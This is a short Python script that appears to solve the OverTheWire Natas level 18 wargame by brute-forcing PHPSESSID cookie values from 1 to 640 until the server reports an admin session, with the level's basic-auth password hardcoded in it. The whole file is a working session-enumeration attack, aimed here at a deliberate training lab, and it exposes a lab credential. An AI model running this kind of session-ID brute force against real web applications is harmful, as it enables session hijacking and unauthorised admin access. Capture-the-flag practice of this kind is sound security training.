import requests
from requests.auth import HTTPBasicAuth

user = 'natas18'
password = '6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ'

url = "http://natas18.natas.labs.overthewire.org" 
auth = HTTPBasicAuth('natas18', '6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ')  #change the password inside the brackets to your one

max_id = 640

for sessid in range(1, max_id + 1):
    cookies = {"PHPSESSID": str(sessid)}
    response = requests.get(url, cookies=cookies, auth=auth)
    
    if "You are an admin" in response.text:
        print(f"[+] Admin session found! PHPSESSID={sessid}")
        print(response.text)
        break
    
    else:
        print(f"[-] PHPSESSID={sessid} - Not admin")
